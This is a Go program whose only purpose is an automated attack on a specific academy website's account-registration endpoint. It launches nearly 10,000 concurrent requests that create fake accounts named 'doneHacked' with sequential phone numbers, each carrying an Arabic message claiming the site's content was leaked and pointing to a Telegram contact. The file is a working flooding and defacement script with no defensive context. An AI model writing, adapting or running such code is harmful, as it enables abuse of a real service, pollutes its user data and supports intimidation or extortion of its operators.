package main

import (
	"bytes"
	"encoding/json"
	"fmt"
	"io"
	"log/slog"
	"net/http"
	"os"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/bytedance/gopkg/util/logger"
	"github.com/gin-gonic/gin"
)

const (
	endpointURL   = "https://auth.acadimiat.com/account/new-user"
	totalRequests = 10000
)

type NewUserPayload struct {
	AcademyID       string `json:"academyId"`
	ConfirmPassword string `json:"confirmPassword"`
	Email           string `json:"email"`
	Fullname        string `json:"fullname"`
	Password        string `json:"password"`
	Phone           string `json:"phone"`
}

type RequestResult struct {
	ID     int
	Status int
	Body   string
	Err    error
}

func sendRequest(client *http.Client, id int, payload []byte) RequestResult {
	req, err := http.NewRequest(http.MethodPost, endpointURL, bytes.NewReader(payload))
	if err != nil {
		return RequestResult{ID: id, Err: err}
	}

	req.Header.Set("Accept", "application/json")
	req.Header.Set("Content-Type", "application/json")

	resp, err := client.Do(req)
	if err != nil {
		return RequestResult{ID: id, Err: err}
	}
	defer resp.Body.Close()

	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return RequestResult{
			ID:     id,
			Status: resp.StatusCode,
			Err:    err,
		}
	}

	return RequestResult{
		ID:     id,
		Status: resp.StatusCode,
		Body:   strings.TrimSpace(string(body)),
	}
}

func logResult(logger *slog.Logger, result RequestResult) {
	if result.Err != nil {
		logger.Error(
			"request failed",
			"request", result.ID,
			"status", result.Status,
			"reason", result.Err.Error(),
		)
		return
	}

	reason := result.Body
	if reason == "" {
		reason = http.StatusText(result.Status)
	}

	if result.Status >= 200 && result.Status < 300 {
		logger.Info(
			"request succeeded",
			"request", result.ID,
			"status", result.Status,
			"reason", reason,
		)
		return
	}

	logger.Error(
		"request failed",
		"request", result.ID,
		"status", result.Status,
		"reason", reason,
	)
}

func run() {
	logger := slog.New(slog.NewTextHandler(os.Stdout, nil))

	client := &http.Client{
		Timeout: 20 * time.Second,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}

	results := make(chan RequestResult, totalRequests)

	var wg sync.WaitGroup
	for i := 5; i <= totalRequests; i++ {
		wg.Add(1)
		go func(id int) {
			defer wg.Done()
			results <- sendRequest(client, id, payload(i))
		}(i)
	}

	go func() {
		wg.Wait()
		close(results)
	}()

	for result := range results {
		logResult(logger, result)
	}
}

func payload(increment int) []byte {
	payload, err := json.Marshal(NewUserPayload{
		AcademyID:       "rihlat-alnajah-mae-eabdallah-alturkii",
		ConfirmPassword: "9m]2&f.Sj'%Gtih",
		Email:           fmt.Sprintf("doneHacked%d@icloud.com", increment),
		Fullname:        "تم كشف وتسريب المحتوى بالكامل للتواصل تلجرام @CobraaSupport ",
		Password:        "9m]2&f.Sj'%Gtih",
		Phone:           "+966" + strconv.Itoa(554670000+increment),
	})
	if err != nil {
		logger.Error("failed to marshal request payload", "reason", err.Error())
		os.Exit(1)
	}
	return payload
}

func startA(ctx *gin.Context) {
	run()
}

func main() {
	app := gin.Default()
	app.GET("/", startA)
	app.Run(":8080")
}
